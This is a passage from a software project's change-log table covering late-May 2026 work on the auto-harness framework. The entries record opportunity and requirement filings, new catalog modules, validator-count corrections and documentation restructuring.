| 2026-05-25 | Scope | Promoted [OPP-0026](../opportunities/OPP-0026-distilled-learnings-disposition.md) `proposed` → `exploring` (same-day per the established maintainer-priority cadence — the OPP-0004/0005/0006/0007 pattern). One paired observation appended to `shared-observations.md` — *"Sunsetting a declared-but-unused mechanism must rule out replicating the failure mode at the surviving destination"* — capturing the structural insight behind PRD-0011's rejection of Option B (revive with forcing trigger); satisfies the cycle-end distillation rule that fires on OPP and PRD edits, which CI caught on the first push because the initial PR claim of "rule not triggered" was wrong. Disposition committed: **Option A — Sunset.** Drafted [PRD-0011 — Sunset `distilled-learnings.md`](../requirements/PRD-0011-distilled-learnings-disposition.md) as the paired design, covering 13 must-have FRs: (FR-001) remove the file from `requiredArtifacts` in `knowledge-capture/module.yaml`; (FR-002) remove it from the cycle-end-distillation rule's `requiredAny` satisfier list; (FR-003) remove the audit-trail rule that gates its edits; (FR-004) remove its `sensitivePaths` entry; (FR-005) rewrite the file itself as a one-paragraph dormancy pointer to `operating-principles.md`; (FR-006) update `cycle-end-distillation.md` decision tree to two destinations; (FR-007) update the `knowledge-capture` README; (FR-008) update `docs/knowledge/README.md`; (FR-009) conditional one-paragraph note in `operating-principles.md` claiming the curated-knowledge role; (FR-010) file **ADR-0014 — Sunset `distilled-learnings.md`** as the decision record; (FR-011) verify the harness's own self-dogfood validators stay green; (FR-012) update Diagram 5 (Distillation Trigger Composition); (FR-013) update HARNESS.md knowledge-surfaces row. Three should-have FRs cover the template-side mirror (FR-014), templates README update (FR-015), and an optional review-log entry (FR-016). PRD takes positions on six open questions and explicitly rejects Option B (revive with forcing trigger) and Option C (clarify dormant) for v1, with documented triggers for revisiting either if evidence emerges. `candidates.md` OPP-0026 row bumped to `(exploring; PRD-0011 in flight, drafted 2026-05-25)`; SUMMARY.md gains PRD-0011 entry; `docs/README.md` PRD table extended; OPP-0026 status flipped to `exploring`; Disposition populated. Implementation deferred to a follow-up PR (likely the v0.5.x patch-release window or v0.6.0 alongside PRD-0007). | Same-day OPP→exploring+PRD draft preserves maintainer-priority signal (per the OPP-0004 cadence pattern). Disposition direction was already committed in OPP-0026's Thesis with high confidence; the PRD operationalizes that commitment into a concrete 13-FR delivery plan and records the alternatives' rejection rationale durably. The rejection of Option B is load-bearing: it explicitly prevents the failure mode this PRD removes from `distilled-learnings.md` (a declared destination with a synthetic trigger no one wants) from being recreated against `operating-principles.md`. ADR-0014 is the canonical decision record; PRD-0011 specifies *what* changes and *why*; the implementing PR ships the *how*. Implementation deferred to keep this filing focused on the design commitment — the v1 deliverable is small (~13 FRs across ~8 files) and well-scoped for a single follow-up PR. This row satisfies the kernel + opportunity-capture + knowledge-capture audit-trail floor tripped by the OPP edit + PRD file + cycle-end-distillation rule. | @unclenate | PRD-0011, OPP-0026 |
| 2026-05-25 | Governance | **Phase 0.5 hotfix bundle from the 2026-05-25 documentation-audit refresh.** Combined mechanical fixes + two new OPPs + a session-cycle candidate stub + index reconciliation across SUMMARY.md. **(1) H-d resolved — 8 stale "7 validators" / "seven validators" references corrected** at `platform/validators/README.md:158` (also bumped the integration-test enumeration from 21 to 24 by adding `validate-catalog-counts.sh` to `VALIDATOR_SCRIPTS` in `test_validators_integration.rb`, closing a silently-missed `--help` test coverage gap from v0.5.0), `platform/examples/sample-projects/{submodule-consumer,node-web-saas-postgres}/docs/{project/milestones.md:27, ops/release-checklist.md:31}`, `docs/_assets/README.md:71` (also bumped `35 modules` → `43`, `56 templates` → `59`), `docs/project/dependency-log.md:17`, and `docs/architecture/diagrams.md:353` (Mermaid label). The CHANGELOG.md and audit-doc references are historical narrative and stay as-is. **(2) H-b resolved — `$PLATFORM` → `$PLATFORM_ROOT` standardized** across `platform/workflow/bootstrap-quickstart.md` (Step 2 now opens with an explicit definition block covering submodule-mode, in-tree-mode, and self-checkout-mode `$PLATFORM_ROOT` values, mirroring `ci-integration.md`'s convention) and `platform/workflow/troubleshooting.md` ("Running all validators at once" recipe rewritten with `$PLATFORM_ROOT` plus a forward-pointer to bootstrap-quickstart.md Step 2; recipe extended to cover all 8 validators including doc-references and catalog-counts that the audit's M-i flagged as missing from the chain). **(3) `submodule-integration.md` gained Step 6 — Verify fresh-clone integration** — a new section in the Quick start flow naming the two silent-failure modes (`.harness/` empty after clone-without-recurse-submodules, and SHA-unreachability post-force-push/branch-deletion), with a smoke-test recipe consumers run from a clean directory. Acknowledges PR #58's `-b main` improvement as a complementary intent-clarifier that does not provide a mechanical check. **(4) Two paired observations appended to `shared-observations.md`:** (a) *"Cross-repo declarations have the same silent-drift failure mode as intra-repo doctrine-without-enforcement, and the harness's own CI cannot see them"* — frames the smoke-test gap as the cross-repo instance of the project's already-named "doctrine in prose without enforcement in code" pattern; (b) *"Declared knowledge surfaces without an inbound-flow trigger silently die; operating-principles ate distilled-learnings' lunch"* — the intra-repo sibling, triggered by the maintainer's mid-bundle question about distilled-learnings.md (40 days of zero content despite being a declared `requiredArtifact`). **(5) Two new OPPs filed:** [OPP-0025](../opportunities/OPP-0025-consumer-integration-smoke-test.md) (consumer-side integration smoke test as a first-class harness primitive — CI template + workflow recipe) and [OPP-0026](../opportunities/OPP-0026-distilled-learnings-disposition.md) (sunset / revive / clarify the dormant `distilled-learnings.md`). **Both filed originally as OPP-0023 / OPP-0024 in working tree, renumbered to 0025 / 0026 after PR #59 took the OPP-0023 slot mid-bundle** for the separate Tula-surfaced `validate-doc-references` consumer-aware finding (same renumbering pattern as the OPP-0006 → OPP-0007 collision earlier this session; documented in the renumbered OPPs' Last Updated notes). **(6) Session-cycle orchestration candidate stub** added to `candidates.md` capturing the maintainer's framing: *"there's an as yet undefined optimal set of process steps for a session, and we are missing reviews that could be triggering these powerful automations we've designed."* Frame the ideal session shape end-to-end (start → work → close), produce a taxonomy of review triggers (PR-boundary, session-boundary, time-boundary, count-boundary, audit-boundary), and identify which automations are declared-but-unfired. Held as candidate-stub pending a second concrete instance. **(7) SUMMARY.md index reconciled** — added OPP-0018, 0019, 0020, 0021, 0022 (all previously missing from the OPP list since the 2026-05-24 Tula filing batch), plus the three new OPPs (0023, 0025, 0026). This is itself a direct instance of the M-j list-completeness drift the audit flagged: an index file that hand-lists entries had silently fallen behind the on-disk OPP file set. `docs/README.md` OPP table also extended with 0023 / 0025 / 0026. All validators green after the bundle: catalog-counts (23/23 assertions); placeholders; doc-references. | **Bundling rationale:** all six pieces compose. H-d + H-b are the audit's remaining live mechanical findings on the "do only five things" list (U1 and H-c were already closed by Phase 1). The smoke-test section + OPP-0025 + observation A close the cross-repo silent-failure gap surfaced by the maintainer's fresh-clone-initialization insight earlier in the bundle. The distilled-learnings investigation + OPP-0026 + observation B + session-cycle stub close the intra-repo sibling gap surfaced by the maintainer's mid-bundle question. The SUMMARY.md reconciliation is a direct instance of the M-j drift class — fixing it in this same bundle is the "bundling truth-fixes with catalog growth" pattern from PR #56 applied to a hotfix context. The OPP renumbering (0023→0025, 0024→0026) is the second occurrence of the maintainer-parallel-PR-number-collision pattern this session and reinforces the durable feedback memory that says: fetch open PRs before substantive filings; defer to maintainer's framing when there's a slot conflict; renumber and note the collision in the OPP's metadata. Phase 0.5 closes the "audit refresh said five urgent things; current state and Phase 1 collapsed it to three; this bundle ships those three plus the bonus structural-gap captures the investigation surfaced." Phases 2-4 of ADR-0013 still queued; PRD-0007 implementation still queued (v0.6.0); PRD-0006 still queued (v0.7.0). | @unclenate | ADR-0013, OPP-0025, OPP-0026 |
| 2026-05-25 | Documentation | **Ingested documentation-audit Refresh #1** as `docs/QUALITY-AUDIT-2026-05-25-documentation-refresh.md` (paralleling `QUALITY-AUDIT-2026-05-18.md` and `QUALITY-AUDIT-2026-05-24-documentation.md`). Source: `documentation-audit-2026-05-24/auto-harness-documentation-audit-refresh-2026-05-25.md` (untracked, authored by the maintainer against `bf7265a` / v0.5.2 before PR #57 merged). Audit relocated, source directory removed, `docs/README.md` Security & quality section extended with the new entry. **Audit findings vs. current state (verified at ingest):** U1 (markdownlint `<strong>` blocker) — already closed; the offending `<strong>` tag was removed during Phase 1 implementation before PR #57 merged. H-c (PRD-0008/9/10 missing from `docs/README.md`) — already closed; Phase 1 added all three rows. H-d (8 unwatched "7 validators" sites) — confirmed still live: `platform/validators/README.md:158`, `platform/examples/sample-projects/{submodule-consumer,node-web-saas-postgres}/docs/{project/milestones.md:27, ops/release-checklist.md:31}`, `docs/_assets/README.md:71`, `docs/project/dependency-log.md:17` (the CHANGELOG.md and audit-doc references are historical and stay as-is). M-j (list-completeness drift as an unguarded validation class) — confirmed structural; H-c and M-f are symptoms of the same gap. H-b (`$PLATFORM` vs `$PLATFORM_ROOT`), H-e (examples-README documents 1 of 5 samples), H-f (diagrams #4..#11 unembedded), M-a..M-i — all confirmed open, slated for Phases 2-4 of ADR-0013. **Phase 0.5 hotfix opportunity:** the audit's §3 / §10 "do only five things" list collapsed in scope after ingest verification: U1 + H-c are already closed; H-d remains as a clean ~10-minute find-and-replace pass; H-b remains as the last Phase 0 item. **Surfaced as candidate (not yet filed; the next free OPP slot after the v0.5.x renumbering):** *Validator extension for list-completeness assertions* — generalizes `validate-catalog-counts.sh` from integer-watching to also assert that named indexes (PRD table in `docs/README.md`, template directory map in `templates/README.md`, sample-project list in `examples/README.md`) have an entry per file-on-disk. This is the M-j structural fix and the audit's single highest-leverage recommendation. No artifact changes beyond the relocation, index update, and this entry. | The audit was authored before PR #57 merged, so its "urgent" U1 and "still-stale" H-c items were rendered moot by the time of ingest; capturing this discrepancy in the change-log preserves the audit-vs-current-state diff so the document itself can be read as-of-its-write-time without misleading future readers. Relocating into `docs/` follows the established pattern (paralleling the 2026-05-18 and 2026-05-24 audits already under governance); kept the audit content unmodified (audits are author-against-state artifacts; current-state context belongs in the ingest entry, not in the audit prose). The structural finding M-j — list-completeness as a distinct validation class — is exactly the kind of OPP candidate the opportunity-capture module exists to surface; filing it as a real OPP is a clean next step after the Phase 0.5 hotfix lands. | @unclenate | ADR-0013 |
| 2026-05-25 | Discovery | Filed OPP-0023 — `validate-doc-references.sh` hard-fails (exit 2) for submodule consumers because it requires a `<root>/platform/` tree and never reaches its general markdown-link-resolution pass on consumer docs; and the consumer CI template (`platform/templates/ci/github-actions.yml`) includes a doc-references step that `platform/workflow/ci-integration.md`'s minimal workflow omits — so following the template reds a consumer's CI. Surfaced by the Tula brownfield onboarding when wiring the validator chain into CI (recorded consumer-side in tula `docs/adr/ADR-0002-ci-validator-gate.md`, which excludes the step as a workaround). Initial bias: make the validator scan consumer `*.md` when no `platform/` exists (skip the platform-specific Pass 1), keep the dogfood self-run unchanged (auto-harness has `platform/`), align the template + guide, and treat "nothing to scan" as exit 0 (reserve exit 2 for genuine misuse). `candidates.md` adds OPP-0023 under "Consumer onboarding & project hygiene"; one paired observation appended to `shared-observations.md`. Status `proposed`; Confidence high. | The first submodule consumer to wire the harness validator chain into CI (Tula) hit this on the first run — a validator that hard-requires the harness's own repo layout is a concrete onboarding stumbling block, and the v0.5.2 agent-native batch just made the harness more attractive to exactly this consumer class. Filed as an OPP (not a direct fix) because the fix shape — make-validator-consumer-aware vs. remove-from-template — is a small design choice the maintainer should ratify, and a validator behavior change warrants the OPP→PRD discipline plus a no-`platform/` self-test fixture. This row is the audit-trail floor for the OPP edit; the paired observation satisfies the distillation rule. | @unclenate | OPP-0023 |
| 2026-05-25 | Documentation | Phase 1 of ADR-0013's documentation IA work — README front-door rebuild. (1) H1 wordmark fixed: `Development Harness` → `auto-harness` (closes audit finding M2 — name dissonance between repo, badges, and H1). (2) Hero SVG embedded at the top of README.md (referencing `docs/_assets/proposed-visuals/hero-before-after.svg`, the proposed mockup that shipped with the audit and was relocated to its current path in PR #56). (3) Value section restructured: one-line bolded value claim + concrete `harness.manifest.yaml` example *above* the TOC; the abstract opening blurb replaced with a "without it / with it" framing that names the failure mode the harness prevents. (4) "What It Does" and "Who This Is For" promoted above the TOC, per the audit's Phase 1 recommendation; the 17-row flat TOC collapsed into a `<details>` block titled "Full table of contents — 17 sections; expand for navigation" (closes audit findings C1 — "buried value" — and M1 — "README is ~570 lines doing four jobs"). (5) The 5-way adoption-path branch moved from *above* the value (where it forced a fork before the reader had context) to *below* the value section as "Adoption paths" — context-before-fork. The submodule-integration path added as the recommended consumption pattern (was missing from the original 5-way list; closes audit C4). (6) Mermaid Diagram 1 (Component Composition) embedded directly in the "How It Works" section, sourced from `docs/architecture/diagrams.md` § 1 (closes audit H1 — "visuals exist but aren't wired into concept docs"). (7) "New here? Start with the README" banners added to `HARNESS.md` and `SUMMARY.md` — signposts at non-README entrypoints route newcomers to the right starting page (per audit Phase 1 recommendation). `SUMMARY.md` H1 also flipped from `Development Harness` to `auto-harness` for wordmark consistency. PR cites ADR-0013 in its commit message and PR body; the kernel/base governance-entrypoint companion rule is pre-empted by ADR-0013 (no per-commit ADR or change-log stub needed beyond this entry). Validators green; markdownlint clean (1 inline-HTML finding fixed by removing a stray `<strong>` tag inside the `<details>` summary, which isn't in the allowed-elements list). One paired process observation captured: *"Documentation reorder costs almost nothing and unblocks the audience the docs were already serving"* — generalizes the "reorder, not rewrite" pattern that Phase 1 exercised. Net new prose: ~2 sentences. Net structural change: substantial. | The audit's headline finding ("The hook exists. It is just buried under the navigation.") was the diagnosis Phase 1 specifically exists to fix. This PR executes that fix exactly — wordmark + hero + value + concrete example + promoted substance + collapsed TOC + demoted fork + embedded diagram + signposts. Each piece is small; the cumulative effect is the 60-second test no longer fails. Phase 2 (mental model click — Core Concepts block, vocabulary, expanded trust-model.md, doctrine rationale) follows in a subsequent PR under the same ADR-0013 umbrella. | @unclenate | ADR-0013 |
| 2026-05-25 | Scope | Promoted OPP-0018 / OPP-0019 / OPP-0021 `proposed` → `accepted` and shipped them as v1 catalog modules under the **v0.5.2 patch release-marker** (Tula agent-native delivery; pure catalog growth, sibling to the v0.5.1 YouBase patch), with paired PRD-0008 / PRD-0009 / PRD-0010. New modules: `architectures/agent-skill-pack` (authored eval-gated skill pack as a delivery topology; requires `docs/architecture/overview.md`; companion rule binds skill-source changes to a matching eval); `management/eval-gated-testing` (sibling to `testing-standard`; binary-graded eval gate; requires `docs/testing/eval-strategy.md`); `delivery/self-hosted-oss` (posture between prototype and production-saas; requires `docs/deployment/self-hosting-guide.md`; declares no conflicts per the `internal-platform` precedent). Three new templates (`skills/authoring-conventions`, `testing/eval-strategy`, `deployment/self-hosting-guide`). Catalog counts: modules_profiles 26→29, modules_all 35→38, templates 56→59 (every assertion site bumped). Propagated to SUMMARY Module Library + PRD list + template sections; `harness-onboarding` SKILL catalog (architectures / delivery / management); `discovery-to-composition` Step 6 rubric; `roadmap.md` (new v0.5.2 section after v0.5.1). Evidence: tula gap analysis §TG1 / §TG2 / §TG3. One distillation observation in `shared-observations.md`. | Maintainer chose to flesh out the three **unblocked** agent-native OPPs from the Tula first pass into modules so the second-pass tula intake profiles against a real catalog rather than one bounded by "no module fits". Marker is **v0.5.2, not v0.8.0**: the 2026-05-24 prioritization examination (#54) anchored v0.8.0 at OpenEMR Phase 1, and this batch is the same pure-catalog-growth / zero-machinery class as the v0.5.1 YouBase patch, so it ships in the patch lane rather than competing with v0.6/v0.7. The other three Tula OPPs stay deferred behind OPP-0013/0016/0022's **US-healthcare-bias guardrail** (international second-evidence required before freezing healthcare artifacts): OPP-0022, OPP-0020, and the OPP-0013 healthcare-fhir/smart sub-modules. Sibling module (not a `testing-standard` mode-field) and no-conflict delivery posture (not symmetric edits to prototype/production-saas) chosen to keep the batch zero-validator-risk; both divergences from the OPP biases are recorded with rationale in the PRDs. This row satisfies the kernel (module.yaml → change-log), opportunity-capture (OPP edits), and knowledge-capture (shared-observations) audit-trail companion rules the batch trips. | @unclenate | PRD-0008, PRD-0009, PRD-0010, OPP-0018, OPP-0019, OPP-0021 |
| 2026-05-25 | Governance | **v0.5.1 "this-week bundle" shipped.** Outcome of the 2026-05-24 prioritization examination (3 parallel agents) that ingested the Tula brownfield batch (OPP-0018..0022) and the standalone documentation audit (`docs/QUALITY-AUDIT-2026-05-24-documentation.md`). Four coordinated pieces in one PR per the agents' "ship-this-week" recommendation: (1) **YouBase catalog growth** — 5 new modules under `platform/profiles/` accepted from OPP-0008/0009/0010: `stacks/node-javascript`, `stacks/coffeescript`, `data/embedded-key-value`, `data/browser-storage`, `domains/cryptographic-identity`. All zero required artifacts. OPP statuses flipped `proposed → accepted` with `Last Updated` notes. Modules added to `SUMMARY.md` Module Library + `candidates.md` status notes + `docs/README.md` OPP/PRD index. (2) **Phase 0 factual fixes from the documentation audit** — `platform/reference/glossary.md` line 66 corrected from "Six validators" to "Eight validators" with full enumeration; `HARNESS.md` line 14-16 corrected from "six Mermaid diagrams" to "eleven"; `platform/workflow/submodule-integration.md` line 31 "seven harness validators" → "eight"; `ADR-0004` status flipped `Proposed → Accepted` with a dated note; new stub `docs/architecture/overview.md` resolves the 15+ dangling references across `SUMMARY.md`, multiple ADRs/PRDs/OPPs, workflow guides, profile READMEs, skills, and templates; `submodule-integration.md` added as the *recommended* adoption path in `how-to-read.md` and `index.md`. (3) **ADR-0013 — Documentation Information Architecture** drafted as the governance umbrella for the 5-phase documentation improvement plan; pre-empts the kernel/base governance-entrypoint companion rule for all subsequent README/HARNESS/AGENTS edits across Phases 1-4 (per the audit § 10 recommendation to author one ADR rather than scatter change-log stubs). (4) **`docs/README.md`** new file — ADR/PRD/OPP index covering all 13 ADRs + 7 PRDs + 22 OPPs with status and cross-references. Auxiliary work bundled in: documentation audit relocated from `documentation-audit-2026-05-24/` (untracked working-tree location) into `docs/QUALITY-AUDIT-2026-05-24-documentation.md` (paralleling the existing `QUALITY-AUDIT-2026-05-18.md`); proposed SVG mockups relocated to `docs/_assets/proposed-visuals/`; SVG references in the audit doc rewritten to match new paths. Catalog counts bumped to reflect 5 new modules: `modules_profiles 26→31`, `modules_all 35→40` — caught by `validate-catalog-counts.sh` at four assertion sites (`how-to-read.md` prose + ASCII art, `diagrams.md` diagram-1 label, `cover-back.svg`), fixed in same PR. One paired process observation captured: *"Bundling truth-fixes with catalog growth produces a higher-confidence shipping unit"* — generalizes the bundling pattern (truth-repair + content addition under one governance umbrella) for future multi-piece prioritization decisions. | Outcome of the 2026-05-25 prioritization examination committing to Option γ (parallel with brownfield-first bias) with the this-week bundle as the immediate move. Per the agents' analysis, this bundle is unambiguously the right immediate step regardless of longer-term sequencing — zero risk, all upside, ships cheap. The bundling rationale is structural (not cargo-cult): Phase 0's count fixes touch the documentation the new modules cross-reference, and ADR-0013 is the governance umbrella under which both halves sit. Sets v0.5.1 as the release target once this PR merges. Wave 2-4 of the documentation audit (Phase 1 README rebuild, Phase 2 vocabulary, Phase 3 visual program, Phase 4 navigation hygiene) will land as subsequent PRs interleaved with PRD-0007 (v0.6.0) and PRD-0006 (v0.7.0) implementation per Option γ. The OPP-0018..0022 Tula cluster slots into v0.6/0.7 alongside OpenEMR Phase 1 per the agent C analysis (minimum-viable subset OPP-0018+0019+0021 = ~2-3 weeks). | @unclenate | ADR-0013, OPP-0008, OPP-0009, OPP-0010 |
| 2026-05-24 | Scope | **Prioritization examination committed; v0.5.1 patch added; v0.8.0 anchored at OpenEMR Phase 1.** Examination conducted via three parallel sub-agents analyzing the YouBase OPP cluster (OPP-0008/0009/0010), the OpenEMR OPP cluster (OPP-0011..0017), and cross-cutting sequencing against PRD-0006/PRD-0007. Key findings synthesized: (1) **YouBase cluster is ~3 hours of engineering, pure catalog growth, zero machinery.** All three OPPs ship zero required artifacts; the cluster slots in as a v0.5.1 patch without disrupting the v0.6/v0.7 sequence. (2) **OpenEMR cluster is structurally larger** (7 OPPs, 16-24 weeks for full cluster) with an internal dependency tree where OPP-0013 (healthcare family) is the anchor and OPP-0014/0015/0016/0017 are satellites — a textbook second instance of the anchor-satellite pattern from OPP-0007. Phase 1 minimum-viable = OPP-0011 (PHP) + OPP-0012 (SQL generalization) + OPP-0013 core (5 of 12 sub-modules); ~4-6 weeks. (3) **PRD-0006 ↔ PRD-0007 swap is technically reversible but operationally not** — the cross-cutting analysis identified that Observation A (which connects trust-tier to canonical-position) is a *follow-up* OPP, not part of v1 of either PRD; at v1 the two are independent. Re-swapping a day-old decision is decision-thrash. Sequence committed: **v0.5.1 YouBase patch → v0.6.0 PRD-0007 → v0.7.0 PRD-0006 → v0.8.0 OpenEMR Phase 1 → v0.9+ OpenEMR Phase 2/3 + sibling-observation follow-ups (A, B, D)**. Roadmap.md updated to reflect the full sequence with effort estimates per phase. v0.5.1 added as a new section ahead of v0.6.0; v0.8.0 expanded with OpenEMR Phase 1 detail; v0.8+ section retained for the sibling-observation follow-ups (renamed for clarity). | The maintainer requested an examination after the brownfield OPP filings (PRs #49, #50) landed during the in-flight priority-swap PR (#51), since those 10 new OPPs hadn't been weighed in the earlier examination. Spinning up three parallel agents (rather than serial analysis) gave: (a) faster turnaround, (b) genuinely independent analysis per cluster, (c) the cross-cutting agent forced the dependency tree explicit. The single-best-pick recommendation (Option A — YouBase patch + retain swap + add OpenEMR Phase 1 at v0.8) wins on three axes: cheap quick win (YouBase), respects the recent decision (no thrash), and treats OpenEMR with the dedicated PRD-pass discipline its scope warrants. The decision is captured in the roadmap + this change-log entry as a single epistemic act rather than spread across multiple smaller PRs — the analysis happened in one examination and lands in one record. | @unclenate | — |
| 2026-05-24 | Scope | **Swapped implementation order: PRD-0007 (canonical-position) ahead of PRD-0006 (trust-tier-enforcement).** v0.6.0 release-marker is now canonical-position; v0.7.0 becomes trust-tier-enforcement. Original plan was the reverse. Rationale (per the audit-trajectory examination 2026-05-24): (1) **Field evidence beats audit evidence** — OPP-0007 came from a real consumer (`municipal-brain`) hitting the canonical-position gap in production this week; PRD-0006 came from my audit, which is good signal but lower than active consumer use. (2) **Smaller initial scope** — PRD-0007 is a new opt-in module + two templates + two companion rules; PRD-0006 is schema migration + new validator + dogfood pass across 9 existing modules + multi-doc updates. (3) **Better downstream unblocking** — three follow-up OPPs (Observations A, B, D) depend on canonical-position as prerequisite; trust-tier v1 doesn't unblock anything similar. (4) **Trust-tier v2 (session-level enforcement) actually wants canonical-position citations** as the rationale surface for validator opt-outs per Observation A; doing trust-tier first means redoing the override-rationale design later when canonical-position lands. Version-markers updated in both PRDs to reflect the new order; PRD-0007 now targets v0.6.0; PRD-0006 targets v0.7.0; both PRDs gained explicit "swapped 2026-05-24" notes pointing here. Documentation companion updates landed in the same PR: (a) two new diagrams in `docs/architecture/diagrams.md` — Diagram 10 (Canonical-Position Artifact Flow: visualizes citation rule + ratification rule + review-artifact composition) and Diagram 11 (Anchor-Satellite Filing Pattern: visualizes the OPP-as-anchor + satellite-observations + bundled-vs-deferred decision tree); diagram count 9→11. (b) Back cover SVG diagrams count bumped 9→11. (c) New `docs/roadmap.md` surface — released (v0.5.0) / planned (v0.6.0 canonical-position, v0.7.0 trust-tier, v0.8+ follow-ups) / toward-v1.0; cross-linked from SUMMARY.md Start Here. (d) Cross-link added from `platform/workflow/extending-the-harness.md` to the anchor-satellite pattern. (e) PRD-0007 gains Cross-references entry pointing at Diagram 10. **Caveat:** this swap analysis pre-dated PRs #49 (OPP-0008..0010 YouBase brownfield) and #50 (OPP-0011..0017 OpenEMR brownfield) which merged while this work was in-flight on a separate branch. Those 10 new OPPs represent additional priority candidates that the next examination should ingest — particularly the brownfield catalog-coverage cluster which may unblock more consumer adoption than either PRD-0006 or PRD-0007 individually. Roadmap surface to be updated in a follow-up to reflect the brownfield-OPP backlog explicitly. | The audit-trajectory examination requested by the maintainer pre-empted the next implementation push (originally going to be PRD-0006). Re-prioritization decisions are themselves part of the audit-driven cadence — capturing the swap with explicit rationale lets future readers (or future-me) reconstruct why the order changed. The documentation companion updates (diagrams, roadmap, cross-links) were bundled in the same PR because they reflect the same epistemic shift. The brownfield-OPP caveat is honest about the analysis's incomplete information — the next prioritization examination should explicitly weigh the brownfield work against PRD-0006/PRD-0007. | @unclenate | PRD-0006, PRD-0007, OPP-0006, OPP-0007 |
| 2026-05-24 | Governance | Added a Markdown-table authoring caveat to `docs/operating-principles.md` § 8 (Prefer Text Representations): never put a raw pipe inside an inline code span inside a Markdown table cell — the renderer parses it as a column delimiter, silently breaking the table (markdownlint MD056) and cascading into spurious MD038 code-span warnings. Documents the three safe alternatives (slashes, prose, escaped pipes) and cites the concrete incident that motivated it: the OPP-0011..0017 batch's change-log row carried a four-engine enum code span whose pipes reported nine columns where six were expected, fixed twice during PR #50. Framed as a corollary of § 8 (Markdown stays the right choice; the table sub-syntax has a trap worth naming), not an exception to it. | Cheap-satisfier discipline (ADR-0010): this is synthesis of a confirmed, twice-observed authoring failure into a durable citable rule, not a new design decision — so no ADR/PRD is spawned and a change-log entry is the appropriate weight, exactly as the § 8 addition itself (2026-05-23) was handled. Canonizing it in operating-principles (rather than siloing it in an agent's private memory) keeps the learning in the git-tracked, shareable store per the harness's own "private memory is a cache, not the canonical store" doctrine. | @unclenate | — |
| 2026-05-24 | Discovery | Filed five new candidate OPPs (OPP-0018..0022) and augmented two existing healthcare OPPs (OPP-0013, OPP-0016) from the **Tula** brownfield onboarding — the third external first-pass of 2026-05-24 (OpenClaw personal-health-agent skill pack, fork at `unclenate/tula`). Originating evidence: consumer gap analysis at tula `docs/knowledge/harness-coverage-gap-analysis.md` (§TG1..TG6). Distinct gap class from the YouBase/OpenEMR stack-breadth batches — **delivery-topology breadth for agent-native products**. OPP-0018 (authored eval-gated agent **skill-pack** as a delivery topology; bias `architectures/agent-skill-pack` + thin `domains/openclaw`). OPP-0019 (binary-eval quality gate as a consumer **testing posture**; bias `testing-standard` `mode: eval-gate`). OPP-0020 (**evaluation & safety tooling** — Waza / GAIA / UK-AISI Inspect — as auto-harness *toolchain components*, not mere awareness; inbound complement to OPP-0001; explicit maintainer signal). OPP-0021 (`delivery/self-hosted-oss` posture, between `prototype` and `production-saas`). OPP-0022 (**patient-facing health-agent safety** — triage gating, draft-never-send, non-diagnostic stance, PHI workspace boundary, indirect-injection-via-ingestion — patient-side counterpart to OPP-0013's operator-side family). Augmentation: OPP-0013 + OPP-0016 gain Tula as the role-distinct **second healthcare consumer** (patient-authorized SMART client vs OpenEMR's server/provider-launch) plus a **US-healthcare-bias guardrail**. `candidates.md` gains a "From Tula" sub-cluster and is reframed as a 3rd brownfield batch. Two architectural observations appended to `shared-observations.md`: (a) agent-native delivery as a second catalog-gap class distinct from stack/data breadth; (b) US-healthcare bias — both healthcare evidence points are American (OpenEMR ONC/HIPAA; Tula Epic-MyChart/HIPAA §164.526/US-Core), international second-evidence (EHDS, Near/Far East; OpenMRS) required before freezing any healthcare artifact. All five OPPs `proposed`; no PRD pass. | Third external brownfield onboarding closes the discovery loop on a consumer kind the prior two did not exercise: an agent-native product whose unit of delivery is an eval-gated skill pack on a runtime, not an app or a service. The catalog's conventional layers described Tula's surface cleanly; the miss concentrated entirely in delivery topology — evidence that the next catalog-breadth investment is agent-native delivery, not more language stacks. The Waza-as-component direction (OPP-0020) was an explicit maintainer signal during the pass and is the inbound complement to OPP-0001's outbound governance export. Healthcare was deliberately NOT re-filed from scratch — OpenEMR already covers it operator-side; Tula augments OPP-0013/0016 as the patient-side second consumer OPP-0013's own Risks section asked for. The US-bias guardrail is a maintainer priority: prevent baking US health-system cultural/economic assumptions into module shapes before international evidence arrives. Batch-filed as one Discovery entry per the OPP-0008/0011 precedent; single-PR landing preserves the cross-references among the five. Distillation companion rule satisfied by construction (two substantive observations); this row satisfies the knowledge-capture + opportunity-capture audit-trail floor tripped by the OPP and shared-observations edits. | @unclenate | OPP-0018, OPP-0019, OPP-0020, OPP-0021, OPP-0022; aug OPP-0013, OPP-0016 |
| 2026-05-24 | Discovery | Filed seven new candidate OPPs (OPP-0011..0017) from the OpenEMR brownfield canonization session at `unclenate/openemr@eced4ce`. Originating evidence is the consumer-project gap analysis at `docs/knowledge/harness-coverage-gap-analysis.md` (20 numbered gaps grouped by harness artifact type: modules, templates, skills, validators, compositions). OPP-0011 (PHP stack family): `stacks/php` module + `harness-php` skill + `validate-php-strict-types.sh` + `validate-conventional-commits.sh`. OPP-0012 (SQL data engine generalization): rename `data/relational-postgres` → `data/relational-sql` with an `engine` sub-field (postgres / mysql / mariadb / sqlite), preserving 95% of required-artifact content. OPP-0013 (healthcare domain family): decomposed `domains/healthcare-*` family of 12 sub-modules (`-fhir`, `-hl7v2`, `-smart-on-fhir`, `-ccda`, `-eprescribing`, `-cdr`, `-cqm`, `-phi-encryption`, `-audit-log`, `-direct-messaging`, `-ehi-export`, `-patient-portal`) + `templates/healthcare/` (8 templates) + `harness-healthcare` skill + `healthcare-full-ehr.yaml` convenience composition. OPP-0014 (polyglot-companion-services): new module for the "one language per service surface" pattern, triggered by OpenEMR's ccdaservice Node.js companion. OPP-0015 (regulated-compliance pattern): `domains/regulated-compliance` module + compliance templates + `regulated-saas.yaml` composition, generalizing the Inferno ONC G10 external-test-kit pattern beyond healthcare. OPP-0016 (specialist healthcare review skills): refinement-layer skill family (`harness-fhir`, `harness-hl7v2`, `harness-onc-certification`, `harness-phi-audit`, `harness-encryption-review`, `harness-rbac-review`). OPP-0017 (legacy-coexistence templates + PHI tripwire validator): six templates — three coexistence (`upgrade-vault-history`, `dual-data-layer-migration`, `template-engine-migration`) plus three auth (`oauth2-with-smart-scopes`, `acl-rbac-design`, `sub-app-portal-auth`) — and the `validate-no-phi-in-logs.sh` validator. Three paired observations appended to `shared-observations.md` covering (a) the cross-consumer convergence on the stack-catalog-breadth gap (OPP-0008 from YouBase + OPP-0011 from OpenEMR within 24h), (b) the module-sizing principle "consumer-audience granularity is the load-bearing axis" surfaced by the healthcare-family decomposition pressure, (c) a second-instance confirmation of the YouBase observation "Brownfield onboarding is the harness's highest-leverage catalog-gap discovery mechanism" (lifting its confidence 